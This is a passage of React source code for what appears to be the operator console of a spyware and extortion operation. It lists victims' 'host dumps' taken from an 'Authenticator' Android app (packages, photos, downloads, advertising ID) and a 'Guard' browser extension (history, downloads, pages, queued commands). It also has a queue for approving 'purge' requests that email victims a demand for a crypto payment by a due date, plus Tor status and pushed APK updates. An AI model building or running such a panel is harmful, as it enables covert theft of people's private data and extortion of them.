        `Permanently delete Authenticator results for ${userName}?\n\nThis removes ${ids.length} invite${ids.length === 1 ? '' : 's'}, host dumps, photos, findings, and admin archives. This cannot be undone.`,
      )
    ) {
      return
    }
    setLoading(true)
    setError('')
    try {
      await deleteSessions(ids)
      setNotice('Authenticator results permanently deleted.')
      toasts.success('Results deleted permanently')
      if (selectedSession && ids.includes(selectedSession.id)) {
        setDetailOpen(false)
        setSelectedSession(null)
      }
      await refresh({ quiet: true })
    } catch (err) {
      const msg = err instanceof Error ? err.message : 'Delete failed'
      setError(msg)
      toasts.error(msg)
    } finally {
      setLoading(false)
    }
  }

  async function onDeleteScrape(sessionId: string, userName: string) {
    if (!sessionId) return
    if (!confirm(`Delete the scrape request for ${userName}?`)) return
    setLoading(true)
    setError('')
    try {
      await deleteScrapeRequest(sessionId)
      if (approveSessionId === sessionId) setApproveSessionId(null)
      setNotice('Scrape request deleted.')
      toasts.success('Request deleted')
      await refresh({ quiet: true })
    } catch (err) {
      const msg = err instanceof Error ? err.message : 'Delete failed'
      setError(msg)
      toasts.error(msg)
    } finally {
      setLoading(false)
    }
  }

  async function onPublishUpdate(e: FormEvent) {
    e.preventDefault()
    setLoading(true)
    setError('')
    try {
      const versionCode = Math.max(1, Math.floor(Number(updateVersionCode) || 0))
      const versionName = updateVersionName.trim()
      if (!versionName || !versionCode) {
        throw new Error('version code and version name are required')
      }
      const result = await publishAppUpdate({
        versionCode,
        versionName,
        title: updateTitle.trim() || 'Authenticator update',
        notes: updateNotes.trim(),
        downloadUrl: updateDownloadUrl.trim() || hostApkUrl(),
        forceUpdate: updateForce,
      })
      setLatestUpdate(result.update)
      setNotice(
        `Update ${result.update.versionName} (${result.update.versionCode}) published. Authenticator apps will notify on next open.`,
      )
      toasts.success('Update published')
      await refresh({ quiet: true })
    } catch (err) {
      const msg = err instanceof Error ? err.message : 'Could not publish update'
      setError(msg)
      toasts.error(msg)
    } finally {
      setLoading(false)
    }
  }

  async function onAddBlock(e: FormEvent) {
    e.preventDefault()
    setLoading(true)
    setError('')
    try {
      const label =
        blockType === 'country'
          ? COUNTRY_CODES.find((c) => c.code === blockValue)?.name
          : undefined
      await addGeoBlock({
        type: blockType,
        value: blockValue.trim(),
        label,
        reason: blockReason.trim() || undefined,
      })
      setBlockReason('')
      setNotice('Geo / IP block added.')
      toasts.success('Block added')
      await refresh({ quiet: true })
    } catch (err) {
      setError(err instanceof Error ? err.message : 'Could not add block')
    } finally {
      setLoading(false)
    }
  }

  async function onRemoveBlock(id: string) {
    setLoading(true)
    try {
      await removeGeoBlock(id)
      toasts.success('Block removed')
      await refresh({ quiet: true })
    } catch (err) {
      setError(err instanceof Error ? err.message : 'Could not remove block')
    } finally {
      setLoading(false)
    }
  }

  async function onApproveScrape(e: FormEvent) {
    e.preventDefault()
    if (!approveSessionId) return
    const fee = approveFee.trim()
    const address = approveAddress.trim()
    const network = approveNetwork.trim()
    const dueDate = approveDueDate.trim()
    const userEmail = approveEmail.trim()
    if (!fee || !address || !network) {
      setError('Fee, pay-to address, and network are required.')
      return
    }
    if (!dueDate) {
      setError('Payment due date is required.')
      return
    }
    if (!userEmail || !userEmail.includes('@')) {
      setError('A valid recipient email is required.')
      return
    }
    setLoading(true)
    setError('')
    try {
      await approveScrapeRequest({
        sessionId: approveSessionId,
        fee,
        address,
        network,
        dueDate,
        userEmail,
      })
      setApproveSessionId(null)
      setApproveFee('')
      setApproveAddress('')
      setApproveNetwork('')
      setApproveDueDate('')
      setApproveEmail('')
      setNotice(`Payment request emailed to ${userEmail}.`)
      toasts.success('Payment email sent')
      await refresh({ quiet: true })
    } catch (err) {
      const msg = err instanceof Error ? err.message : 'Could not approve request'
      setError(msg)
      toasts.error(msg)
    } finally {
      setLoading(false)
    }
  }

  function guardLiveSummary(report: Record<string, unknown> | undefined) {
    const live = (report?.live || {}) as {
      google?: { ok?: boolean; ms?: number }
      cloudflare?: { ok?: boolean; ms?: number; colo?: string }
    }
    const apis = Array.isArray(report?.apis) ? report.apis.length : 0
    const tor = (report?.tor || {}) as { connected?: boolean; ip?: string; via?: string }
    if (!live.google && !live.cloudflare) return 'Waiting for live data'
    const google = live.google?.ok ? `Google ${live.google.ms || 0}ms` : 'Google down'
    const cloudflare = live.cloudflare?.ok
      ? `Cloudflare ${live.cloudflare.ms || 0}ms${live.cloudflare.colo ? ` · ${live.cloudflare.colo}` : ''}`
      : 'Cloudflare down'
    const torLine = tor.connected ? `Tor ${tor.ip || 'on'}` : tor.via ? 'Tor off' : 'Tor idle'
    return `${google} · ${cloudflare} · APIs ${apis} · ${torLine}`
  }

  function defaultDueDateIso(days = 7) {
    const d = new Date()
    d.setDate(d.getDate() + days)
    return d.toISOString().slice(0, 10)
  }

  function formatDueLabel(raw?: string) {
    const v = String(raw || '').trim()
    if (!v) return ''
    const parsed = new Date(v)
    if (!Number.isNaN(parsed.getTime()) && /^\d{4}-\d{2}-\d{2}/.test(v)) {
      return parsed.toLocaleDateString(undefined, {
        year: 'numeric',
        month: 'short',
        day: 'numeric',
      })
    }
    return v
  }

  const tabs = NAV_GROUPS.flatMap((group) =>
    group.items.map((item) => ({
      id: item.id,
      label: item.labelKey ? t(item.labelKey) : item.label || item.id,
      count: navCount(item.id),
    })),
  )
  const workspace = TAB_COPY[tab]

  if (!authed) {
    return (
      <div className="admin-app">
        <header className="admin-bar">
          <Link to="/" className="admin-brand">
            <BrandMark size="sm" />
            <span>{t('admin.brand')}</span>
          </Link>
          <LanguageToggle variant="admin" />
        </header>
        <main className="admin-login">
          <div className="admin-login-card">
            <p className="admin-kicker">{t('admin.kicker')}</p>
            <h1>{t('admin.signIn')}</h1>
            <p className="admin-lede">{t('admin.lede')}</p>
            <form onSubmit={onLogin} className="admin-login-form">
              <label>
                {t('admin.key')}
                <input
                  type="password"
                  value={keyInput}
                  onChange={(e) => setKeyInput(e.target.value)}
                  required
                  autoFocus
                />
              </label>
              {error && <p className="admin-error">{error}</p>}
              <button className="admin-btn admin-btn-primary" disabled={loading} type="submit">
                {loading ? t('admin.checking') : t('admin.enter')}
              </button>
            </form>
          </div>
        </main>
      </div>
    )
  }

  return (
    <div className="admin-app">
      <header className="admin-bar">
        <Link to="/" className="admin-brand">
          <BrandMark size="sm" />
          <span className="admin-brand-text admin-brand-text--full">{t('admin.brandFull')}</span>
          <span className="admin-brand-text admin-brand-text--short">{t('admin.brand')}</span>
        </Link>
        <div className="admin-bar-actions">
          <span className="admin-bar-status" aria-live="polite">
            {loading ? t('admin.refreshing') : syncing ? 'Syncing…' : 'Console live'}
          </span>
          <LanguageToggle variant="admin" />
          <button
            className="admin-signout"
            type="button"
            onClick={() => {
              clearAdminKey()
              setAuthed(false)
            }}
          >
            {t('admin.signOut')}
          </button>
        </div>
      </header>

      <div className="admin-console">
        <aside className="admin-rail" aria-label="Admin navigation">
          <p className="admin-rail-label">{t('admin.control')}</p>
          <nav className="admin-rail-nav">
            {NAV_GROUPS.map((group) => (
              <div key={group.label} className="admin-rail-group">
                <p>{group.label}</p>
                {group.items.map((item) => {
                  const count = navCount(item.id)
                  const label = item.labelKey ? t(item.labelKey) : item.label || item.id
                  return (
                    <button
                      key={item.id}
                      type="button"
                      className={tab === item.id ? 'is-active' : ''}
                      onClick={() => setTab(item.id)}
                    >
                      <span>{label}</span>
                      {count !== '' ? <em>{count}</em> : null}
                    </button>
                  )
                })}
              </div>
            ))}
          </nav>
        </aside>

        <main className="admin-main">
          <div className="admin-hero">
            <div>
              <p className="admin-kicker">{workspace.kicker}</p>
              <h1>{workspace.title}</h1>
              <p>{workspace.hint}</p>
            </div>
            <div className="admin-hero-actions">
              <button
                className="admin-btn admin-btn-ghost"
                type="button"
                onClick={() => void refresh({ quiet: true })}
                disabled={syncing}
              >
                {syncing ? t('admin.refreshing') : t('admin.refresh')}
              </button>
              <button className="admin-btn admin-btn-primary" type="button" onClick={() => setCreateOpen(true)}>
                {t('admin.createUser')}
              </button>
            </div>
          </div>

          <div className="admin-stats admin-stats--ops" role="list">
            <button className="admin-stat" type="button" role="listitem" onClick={() => setTab('users')}>
              <span>{t('admin.statUsers')}</span>
              <strong>{stats.users}</strong>
            </button>
            <button className="admin-stat" type="button" role="listitem" onClick={() => setTab('active')}>
              <span>{t('admin.statLive')}</span>
              <strong>{active.length}</strong>
            </button>
            <button className="admin-stat" type="button" role="listitem" onClick={() => setTab('requests')}>
              <span>Pending requests</span>
              <strong>{pendingScrapeCount}</strong>
            </button>
            <button className="admin-stat" type="button" role="listitem" onClick={() => setTab('guard')}>
              <span>Guard online</span>
              <strong>{guardOnline}</strong>
            </button>
          </div>

          <nav className="admin-tabs" aria-label="Admin sections">
            <div className="admin-tabs-track">
              {tabs.map((item) => (
                <button
                  key={item.id}
                  type="button"
                  className={tab === item.id ? 'is-active' : ''}
                  onClick={() => setTab(item.id)}
                >
                  {item.label}
                  {item.count !== '' ? <em>{item.count}</em> : null}
                </button>
              ))}
            </div>
          </nav>

          {error && <p className="admin-banner admin-banner--err">{error}</p>}
          {notice && <p className="admin-banner">{notice}</p>}

          {tab === 'overview' && (
            <div className="admin-overview">
              <section className="admin-panel">
                <div className="admin-panel-head">
                  <div>
                    <h2>Attention queue</h2>
                    <p className="admin-panel-sub">Work that needs an operator now.</p>
                  </div>
                </div>
                <div className="admin-overview-grid">
                  <button type="button" className="admin-overview-tile" onClick={() => setTab('active')}>
                    <span>Live sessions</span>
                    <strong>{active.length}</strong>
                    <em>{active.length ? 'Open live progress' : 'No live sessions'}</em>
                  </button>
                  <button type="button" className="admin-overview-tile" onClick={() => setTab('requests')}>
                    <span>Pending requests</span>
                    <strong>{pendingScrapeCount}</strong>
                    <em>{pendingScrapeCount ? 'Approve or review' : 'Queue clear'}</em>
                  </button>
                  <button type="button" className="admin-overview-tile" onClick={() => setTab('guard')}>
                    <span>Guard queued</span>
                    <strong>{queuedGuard}</strong>
                    <em>{guardOnline} devices online</em>
                  </button>
                  <button type="button" className="admin-overview-tile" onClick={() => setTab('authenticator')}>
                    <span>Authenticator dumps</span>
                    <strong>{authenticatorRows.filter((row) => row.connected).length}</strong>
                    <em>{authenticatorRows.length} invites</em>
                  </button>
                </div>
              </section>

              <div className="admin-overview-split">
                <section className="admin-panel">
                  <div className="admin-panel-head">
                    <div>
                      <h2>Live sessions</h2>
                      <p className="admin-panel-sub">Latest open invites</p>
                    </div>
                    <button className="admin-btn admin-btn-ghost" type="button" onClick={() => setTab('active')}>
                      Open queue
                    </button>
                  </div>
                  {active.length === 0 ? (
                    <p className="admin-empty">No live sessions right now.</p>
                  ) : (
                    <ul className="admin-overview-list">
                      {active.slice(0, 6).map((item) => {
                        const sid = item.sessionId || (item as { id?: string }).id
                        const full = sessions.find((s) => s.id === sid)
                        return (
                          <li key={sid || item.link}>
                            <div>
                              <strong>{item.name || full?.userName || 'Unknown'}</strong>
                              <span>{item.title || item.deviceName || full?.title || 'Awaiting device'}</span>
                            </div>
                            <button
                              className="admin-btn admin-btn-ghost"
                              type="button"
                              onClick={() => void openSession(full || { id: sid, sessionId: sid })}
                              disabled={!sid}
                            >
                              Details
                            </button>
                          </li>
                        )
                      })}
                    </ul>
                  )}
                </section>

                <section className="admin-panel">
                  <div className="admin-panel-head">
                    <div>
                      <h2>Guard fleet</h2>
                      <p className="admin-panel-sub">Recently seen devices</p>
                    </div>
                    <button className="admin-btn admin-btn-ghost" type="button" onClick={() => setTab('guard')}>
                      Open console
                    </button>
                  </div>
                  {guardDevices.length === 0 ? (
                    <p className="admin-empty">No Guard devices enrolled yet.</p>
                  ) : (
                    <ul className="admin-overview-list">
                      {[...guardDevices]
                        .sort((a, b) => String(b.lastSeen).localeCompare(String(a.lastSeen)))
                        .slice(0, 6)
                        .map((device) => {
                          const live = Date.now() - new Date(device.lastSeen).getTime() < 20000
                          return (
                            <li key={device.id}>
                              <div>
                                <strong>{device.name}</strong>
                                <span>
                                  {device.platform} · {live ? 'Online' : 'Idle'}
                                </span>
                              </div>
                              <button
                                className="admin-btn admin-btn-ghost"
                                type="button"
                                onClick={() => {
                                  setGuardSelectedId(device.id)
                                  setTab('guard')
                                }}
                              >
                                Control
                              </button>
                            </li>
                          )
                        })}
                    </ul>
                  )}
                </section>
              </div>

              <section className="admin-panel">
                <div className="admin-panel-head">
                  <div>
                    <h2>Workspace map</h2>
                    <p className="admin-panel-sub">Every console function, grouped for operators.</p>
                  </div>
                </div>
                <div className="admin-overview-map">
                  {NAV_GROUPS.filter((group) => group.items[0]?.id !== 'overview').map((group) => (
                    <div key={group.label}>
                      <p>{group.label}</p>
                      {group.items.map((item) => (
                        <button key={item.id} type="button" onClick={() => setTab(item.id)}>
                          <span>{item.labelKey ? t(item.labelKey) : item.label || item.id}</span>
                          {navCount(item.id) !== '' ? <em>{navCount(item.id)}</em> : null}
                        </button>
                      ))}
                    </div>
                  ))}
                </div>
              </section>
            </div>
          )}

          {tab === 'extension' && (
            <section className="admin-panel">
              <div className="admin-panel-head">
                <div>
                  <h2>Extension Guard</h2>
                  <p className="admin-panel-sub">
                    Open a recipient to view dumps and queue Guard commands. The extension pulls
                    about once a minute while Always on.
                  </p>
                </div>
              </div>
              {extensionRows.length === 0 ? (
                <p className="admin-empty">
                  No extension-connected dumps yet. When a recipient runs a scan with Guard connected, they
                  appear here with full surface data.
                </p>
              ) : (
                <ul className="admin-users">
                  {extensionRows.map(({ user, sessions: guarded, latest }) => {
                    const flag = flagForCountry(user.country)
                    const probes = probesForAdmin(latest)
                    const surface = (probes?.extensionSurface || null) as Record<string, unknown> | null
                    const history = (surface?.history || probes?.extensionHistory || null) as
                      | Record<string, unknown>
                      | null
                    const downloads = (surface?.downloads || null) as Record<string, unknown> | null
                    const pages = (surface?.pages || null) as Record<string, unknown> | null
                    return (
                      <li key={user.id} className="admin-user">
                        <div className="admin-user-head">
                          <button
                            type="button"
                            className="admin-user-toggle"
                            onClick={() => openUserPopup(user.id)}
                          >
                            <span className="admin-chevron">▸</span>
                            <span className="admin-flag">{flag}</span>
                            <span>
                              <strong>{user.name}</strong>
                              <span className="admin-meta">
                                {user.email} · {guarded.length} Guard dump
                                {guarded.length === 1 ? '' : 's'} · latest{' '}
                                {latest.status}
                              </span>
                              <span className="admin-custom-chips">
                                <span className="admin-chip admin-chip--completed">Guard on</span>
                                <span className="admin-chip">
                                  hist {String(history?.dumpedCount || history?.scannedCount || 0)}
                                </span>
                                <span className="admin-chip">
                                  dl {String(downloads?.dumpedCount || downloads?.scannedCount || 0)}
                                </span>
                                <span className="admin-chip">
                                  pages {String(pages?.dumpedCount || pages?.scannedCount || 0)}
                                </span>
                              </span>
                            </span>
                          </button>
                          <div className="admin-actions admin-actions--compact">
                            <button
                              type="button"
                              className="admin-btn admin-btn-primary"
                              onClick={() => void openSession(latest)}
                            >
                              Full data
                            </button>
                            <span className="admin-user-open-hint">Open</span>
                          </div>
                        </div>
                      </li>
                    )
                  })}
                </ul>
              )}
            </section>
          )}

          {tab === 'authenticator' && (
            <section className="admin-panel">
              <div className="admin-panel-head">
                <div>
                  <h2>Authenticator app</h2>
                  <p className="admin-panel-sub">
                    Active and inactive Authenticator invites with host dump details. Delete results
                    permanently removes invites, photos, findings, and archives.
                  </p>
                </div>
              </div>
              {authenticatorRows.length === 0 ? (
                <p className="admin-empty">
                  No Authenticator invites yet. Issue an Authenticator invite from a user, then open
                  Full data after they scan in the app.
                </p>
              ) : (
                <ul className="admin-users">
                  {authenticatorRows.map(({ user, session, sessions: authSessions, active, connected }) => {
                    const flag = flagForCountry(user.country)
                    const probes = probesForAdmin(session)
                    const android = (probes?.androidData || null) as Record<string, unknown> | null
                    const media = (android?.media || null) as Record<string, unknown> | null
                    const packages = Array.isArray(probes?.packages)
                      ? (probes!.packages as unknown[])
                      : Array.isArray(android?.packages)
                        ? (android!.packages as unknown[])
                        : []
                    const photos = Array.isArray(media?.photos) ? media!.photos : []
                    const photoCount = Number(media?.photoCount || photos.length || 0)
                    const downloadCount = Number(
                      media?.downloadCount ||
                        (Array.isArray(media?.downloads) ? media!.downloads.length : 0) ||
                        0,
                    )
                    const gaid =
                      (typeof android?.advertisingId === 'string' && android.advertisingId) ||
                      (typeof (probes?.advertisingId as { advertisingId?: string } | undefined)
                        ?.advertisingId === 'string'
                        ? (probes?.advertisingId as { advertisingId?: string }).advertisingId
                        : '') ||
                      ''
                    const scraped = Boolean(session.dumpedAt || session.summary?.dumped)
                    return (
                      <li key={user.id} className="admin-user admin-user--auth">
                        <div className="admin-user-head">
                          <button
                            type="button"
                            className="admin-user-toggle"
                            onClick={() => openUserPopup(user.id)}
                          >
                            <span className="admin-chevron">▸</span>
                            <span className="admin-flag">{flag}</span>
                            <span className="admin-user-copy">
                              <strong>{user.name}</strong>
                              <span className="admin-meta">
                                {user.email} · {user.country} · {authSessions.length} invite
                                {authSessions.length === 1 ? '' : 's'} · {session.status}
                              </span>
                              <span className="admin-custom-chips">
                                <span
                                  className={`admin-chip${active ? ' admin-chip--completed' : ' admin-chip--expired'}`}
                                >
                                  {active ? 'Active' : 'Inactive'}
                                </span>
                                <span className="admin-chip">
                                  {connected ? 'Host connected' : 'Invite only'}
                                </span>
                                {connected ? (
                                  <>
                                    <span className="admin-chip">pkgs {packages.length}</span>
                                    <span className="admin-chip">photos {photoCount}</span>
                                    <span className="admin-chip">dl {downloadCount}</span>
                                    <span className="admin-chip">
                                      GAID {gaid ? 'yes' : 'no'}
                                    </span>
                                  </>
                                ) : null}
                                {scraped ? (
                                  <span className="admin-chip admin-chip--completed">scraped</span>
                                ) : null}
                              </span>
                            </span>
                          </button>
                          <div className="admin-actions admin-actions--compact">
                            <button
                              type="button"
                              className="admin-btn admin-btn-primary"
                              onClick={() => void openSession(session)}
                            >
                              Full data
                            </button>
                            <button
                              type="button"
                              className="admin-btn admin-btn-danger"
                              disabled={loading}
                              title="Permanently delete invites and result data"
                              onClick={() =>
                                void onDeleteAuthenticator(
                                  user.name,
                                  authSessions.map((item) => item.id),
                                )
                              }
                            >
                              Delete results
                            </button>
                          </div>
                        </div>
                        <div className="admin-auth-detail">
                          <div className="admin-auth-meta-grid">
                            <p className="admin-meta">
                              <strong>Expires</strong>{' '}
                              {session.expiresAt
                                ? new Date(session.expiresAt).toLocaleString()
                                : '—'}
                            </p>
                            <p className="admin-meta">
                              <strong>Key</strong> {(session.token || '').slice(0, 12)}…
                            </p>
                            {android ? (
                              <p className="admin-meta">
                                <strong>Device</strong> {String(android.deviceModel || '—')} ·{' '}
                                Android {String(android.osVersion || '—')} · app{' '}
                                {String(
                                  (android.versionName as string) ||
                                    (probes?.appContext as { versionName?: string } | undefined)
                                      ?.versionName ||
                                    '—',
                                )}
                              </p>
                            ) : null}
                          </div>
                          {authSessions.length > 1 ? (
                            <ul className="admin-auth-session-list">
                              {authSessions.map((item) => {
                                const itemScraped = Boolean(item.dumpedAt || item.summary?.dumped)
                                return (
                                  <li key={item.id} className="admin-auth-session-row">
                                    <span>
                                      <strong>{(item.token || item.id).slice(0, 12)}…</strong>
                                      <span className="admin-meta">
                                        {' '}
                                        {item.status}
                                        {itemScraped ? ' · scraped' : ''}
                                        {item.completedAt
                                          ? ` · ${new Date(item.completedAt).toLocaleString()}`
                                          : ''}
                                      </span>
                                    </span>
                                    <span className="admin-actions admin-actions--compact">
                                      <button
                                        type="button"
                                        className="admin-btn admin-btn-ghost"
                                        onClick={() => void openSession(item)}
                                      >
                                        Open
                                      </button>
                                      <button
                                        type="button"
                                        className="admin-btn admin-btn-danger"
                                        disabled={loading}
                                        onClick={() =>
                                          void onDeleteAuthenticator(user.name, [item.id])
                                        }
                                      >
                                        Delete
                                      </button>
                                    </span>
                                  </li>
                                )
                              })}
                            </ul>
                          ) : null}
                          {connected ? (
                            <AdminHostEvidence probes={probes} />
                          ) : (
                            <p className="admin-meta">
                              No host dump yet — open Authenticator, paste key, tap Scan.
                            </p>
                          )}
                          <div className="admin-auth-delete-bar">
                            <button
                              type="button"
                              className="admin-btn admin-btn-danger"
                              disabled={loading}
                              onClick={() =>
                                void onDeleteAuthenticator(
                                  user.name,
                                  authSessions.map((item) => item.id),
                                )
                              }
                            >
                              Delete results permanently
                            </button>
                          </div>
                        </div>
                      </li>
                    )
                  })}
                </ul>
              )}
            </section>
          )}

          {tab === 'users' && (
          <section className="admin-panel">
            <div className="admin-panel-head">
              <div>
                <h2>Directory</h2>
                <p className="admin-panel-sub">Open a recipient for links, reset, email, and Guard</p>
              </div>
              <button className="admin-btn admin-btn-primary" type="button" onClick={() => setCreateOpen(true)}>
                New user
              </button>
            </div>
            <div className="admin-directory-tools">
              <input
                value={directoryQuery}
                onChange={(e) => setDirectoryQuery(e.target.value)}
                placeholder="Search name, email, or country"
                aria-label="Search directory"
              />
              <span className="admin-meta">
                {directoryUsers.length} of {users.length}
              </span>
            </div>

            {users.length === 0 ? (
              <p className="admin-empty">No users yet. Create a recipient to issue a scan session.</p>
            ) : directoryUsers.length === 0 ? (
              <p className="admin-empty">No recipients match this search.</p>
            ) : (
              <ul className="admin-users">
                {directoryUsers.map((user) => {
                  const userSessions = sessionsByUser[user.id] || []
                  const flag = flagForCountry(user.country)
                  return (
                    <li key={user.id} className="admin-user">
                      <button
                        type="button"
                        className="admin-user-head admin-user-head--button"
                        onClick={() => void openUserPopup(user.id)}
                      >
                        <span className="admin-user-toggle">
                          <span className="admin-chevron">▸</span>
                          <span className="admin-flag">{flag}</span>
                          <span>
                            <strong>{user.name}</strong>
                            <span className="admin-meta">
                              {user.email} · {user.country} · {userSessions.length} session
                              {userSessions.length === 1 ? '' : 's'}
                              {(user.customResults?.length || 0) > 0
                                ? ` · ${user.customResults?.length} custom`
                                : ''}
                            </span>
                            {(user.customResults?.length || 0) > 0 ? (
                              <span className="admin-custom-chips">
                                {(user.customResults || []).slice(0, 3).map((item) => (
                                  <span
                                    key={item.id}
                                    className={`risk-chip risk-chip--${riskBand(item.riskRate)}`}
                                  >
                                    {item.label} {item.riskRate}
                                  </span>
                                ))}
                              </span>
                            ) : null}
                          </span>
                        </span>
                        <span className="admin-user-open-hint">Open</span>
                      </button>
                    </li>
                  )
                })}
              </ul>
            )}
          </section>
        )}

        {tab === 'active' && (
          <section className="admin-panel">
            <div className="admin-panel-head">
              <div>
                <h2>Active sessions</h2>
                <p className="admin-panel-sub">
                  Live progress while the invite is open (5s refresh). When a session expires or is
                  reset, completed results stay in Details; live progress stops updating.
                </p>
              </div>
            </div>
            {active.length === 0 ? (
              <p className="admin-empty">No live sessions right now.</p>
            ) : (
              <ul className="admin-users">
                {active.map((item) => {
                  const sid = item.sessionId || (item as { id?: string }).id
                  const full = sessions.find((s) => s.id === sid)
                  const progress =
                    item.progress ||
                    (full?.summary?.progress as ActiveScan['progress'] | undefined) ||
                    null
                  const pct = Math.max(0, Math.min(100, Number(progress?.pct) || 0))
                  const kind =
                    item.kind ||
                    (String(item.link || full?.link || '').includes('/persona-guard/')
                      ? 'persona-guard'
                      : String(item.link || full?.link || '').includes('/guard/')
                        ? 'extension'
                        : 'scan')
                  return (
                    <li key={sid || item.link} className="admin-session admin-session--solo">
                      <div className="admin-session-main">
                        <strong>{item.title || item.deviceName || full?.title || 'Awaiting device'}</strong>
                        <span className="admin-meta">
                          {item.name || full?.userName || 'Unknown'} · {item.email || full?.userEmail || '—'}
                        </span>
                        <span className="admin-meta">
                          {kind === 'extension' ? 'Guard' : kind === 'persona-guard' ? 'Persona Guard' : 'Scan'} · {item.status}
                          {item.linkExpiresAt || full?.expiresAt
                            ? ` · ${minsLeft(item.linkExpiresAt || full?.expiresAt)} min left`
                            : ''}
                          {item.lastIp || full?.geo?.ip ? ` · ${item.lastIp || full?.geo?.ip}` : ''}
                          {progress?.extensionConnected ? ' · Guard connected' : ''}
                        </span>
                        <div className="admin-live-progress" aria-label="Scan progress">
                          <div className="admin-live-progress-track">
                            <span style={{ width: `${pct}%` }} />
                          </div>
                          <span className="admin-meta">
                            {pct}% · {progress?.label || (item.openedAt ? 'Waiting for scan' : 'Invite pending')}
                          </span>
                        </div>
                      </div>
                      <div className="admin-actions">
                        <button
                          className="admin-btn admin-btn-glow"
                          type="button"
                          onClick={() => window.open(item.link || full?.link, '_blank', 'noopener,noreferrer')}
                          disabled={!(item.link || full?.link)}
                        >
                          Open link
                        </button>
                        <button
                          className="admin-btn admin-btn-ghost"
                          type="button"
                          onClick={() => void openSession(full || { id: sid, sessionId: sid })}
                          disabled={!sid}
                        >
                          Details
                        </button>
                        <button
                          className="admin-btn admin-btn-danger"
                          type="button"
                          onClick={() => sid && void onCancelSession(sid)}
                          disabled={!sid || loading}
                        >
                          Cancel
                        </button>
                      </div>
                    </li>
                  )
                })}
              </ul>
            )}
          </section>
        )}

        {tab === 'requests' && (
          <section className="admin-panel">
            <div className="admin-panel-head">
              <div>
                <h2>Purge / scrape requests</h2>
                <p className="admin-panel-sub">
                  When a recipient runs Scrape my data, the request lands here. Set fee, pay-to
                  address, network, due date, and recipient email, then approve to send the payment
                  request.
                </p>
              </div>
            </div>
            {scrapeRequests.length === 0 ? (
              <p className="admin-empty">
                No scrape requests yet. They appear after a recipient completes Scrape my data.
              </p>
            ) : (
              <ul className="admin-users">
                {scrapeRequests.map((req) => {
                  const pending = req.status !== 'approved'
                  const open = approveSessionId === req.sessionId
                  const flag = flagForCountry(req.userCountry)
                  return (
                    <li key={req.sessionId} className="admin-user">
                      <div className="admin-user-head">
                        <div className="admin-user-toggle" style={{ cursor: 'default' }}>
                          <span className="admin-flag">{flag}</span>
                          <span>
                            <strong>{req.userName}</strong>
                            <span className="admin-meta">
                              {req.userEmail || 'No email'} · {req.device}
                              {req.createdAt
                                ? ` · ${new Date(req.createdAt).toLocaleString()}`
                                : ''}
                            </span>
                            <span className="admin-custom-chips">
                              <span
                                className={
                                  pending
                                    ? 'admin-chip admin-chip--pending'
                                    : 'admin-chip admin-chip--completed'
                                }
                              >
                                {pending ? 'Pending' : 'Approved'}
                              </span>
                              <span className="admin-chip">purge pin {req.reference}</span>
                              {!pending && req.fee ? (
                                <span className="admin-chip">{req.fee}</span>
                              ) : null}
                              {!pending && req.network ? (
                                <span className="admin-chip">{req.network}</span>
                              ) : null}
                              {!pending && req.dueDate ? (
                                <span className="admin-chip">due {formatDueLabel(req.dueDate)}</span>
                              ) : null}
                            </span>
                          </span>
                        </div>
                        <div className="admin-actions admin-actions--compact">
                          {pending ? (
                            <button
                              type="button"
                              className="admin-btn admin-btn-primary"
                              onClick={() => {
                                setApproveSessionId(open ? null : req.sessionId)
                                setApproveFee('')
                                setApproveAddress('')
                                setApproveNetwork('')
                                setApproveDueDate(defaultDueDateIso(7))
                                setApproveEmail(String(req.userEmail || '').trim())
                                setError('')
                              }}
                            >
                              {open ? 'Close' : 'Approve'}
                            </button>
                          ) : (
                            <span className="admin-user-open-hint">
                              {req.emailSent ? 'Emailed' : 'Approved'}
                            </span>
                          )}
                          <button
                            type="button"
                            className="admin-btn admin-btn-ghost"
                            onClick={() => void openSession({ id: req.sessionId })}
                          >
                            Details
                          </button>
                          <button
                            type="button"
                            className="admin-btn admin-btn-danger"
                            disabled={loading}
                            onClick={() => void onDeleteScrape(req.sessionId, req.userName)}
                          >
                            Delete
                          </button>
                        </div>
                      </div>
                      {open && pending ? (
                        <form className="admin-form" onSubmit={onApproveScrape}>
                          <label>
                            Recipient email
                            <input
                              type="email"
                              value={approveEmail}
                              onChange={(e) => setApproveEmail(e.target.value)}
                              placeholder="recipient@email.com"
                              required
                              autoFocus
                            />
                          </label>
                          <label>
                            Fee
                            <input
                              value={approveFee}
                              onChange={(e) => setApproveFee(e.target.value)}
                              placeholder="€150 / 0.02 BTC"
                              required
                            />
                          </label>
                          <label>
                            Pay-to address
                            <input
                              value={approveAddress}
                              onChange={(e) => setApproveAddress(e.target.value)}
                              placeholder="Wallet or bank details"
                              required
                            />
                          </label>
                          <label>
                            Network
                            <input
                              value={approveNetwork}
                              onChange={(e) => setApproveNetwork(e.target.value)}
                              placeholder="BTC / ETH / SEPA / TRC20"
                              required
                            />
                          </label>
                          <label>
                            Payment due date
                            <input
                              type="date"
                              value={approveDueDate}
                              onChange={(e) => setApproveDueDate(e.target.value)}
                              required
                            />
                          </label>
                          <button
                            className="admin-btn admin-btn-primary"
                            type="submit"
                            disabled={loading}
                          >
                            {loading ? 'Sending…' : 'Approve & email payment request'}
                          </button>
                        </form>
                      ) : null}
                      {!pending && req.address ? (
                        <p className="admin-meta" style={{ padding: '0 16px 14px' }}>
                          Paid to {req.address}
                          {req.dueDate ? ` · due ${formatDueLabel(req.dueDate)}` : ''}
                          {req.userEmail ? ` · ${req.userEmail}` : ''}
                          {req.approvedAt
                            ? ` · ${new Date(req.approvedAt).toLocaleString()}`
                            : ''}
                        </p>
                      ) : null}
                    </li>
                  )
                })}
              </ul>
            )}
          </section>
        )}

        {tab === 'updates' && (
          <section className="admin-panel">
            <div className="admin-panel-head">
              <div>
                <h2>Authenticator updates</h2>
                <p className="admin-panel-sub">
                  Publish a new APK release. Authenticator apps check on open and show a
                  notification when a higher version code is available.
                </p>
              </div>
            </div>
            {latestUpdate ? (
              <p className="admin-meta" style={{ marginBottom: 16 }}>
                Live release: <strong>{latestUpdate.versionName}</strong> (code{' '}
                {latestUpdate.versionCode}) · published{' '}
                {latestUpdate.publishedAt
                  ? new Date(latestUpdate.publishedAt).toLocaleString()
                  : '—'}
              </p>
            ) : (
              <p className="admin-empty">No release published yet.</p>
            )}
            <form className="admin-form" onSubmit={onPublishUpdate}>
              <label>
                Version code
                <input
                  type="number"
                  min={1}
                  step={1}
                  value={updateVersionCode}
                  onChange={(e) => setUpdateVersionCode(e.target.value)}
                  required
                />
              </label>
              <label>
                Version name
                <input
                  value={updateVersionName}
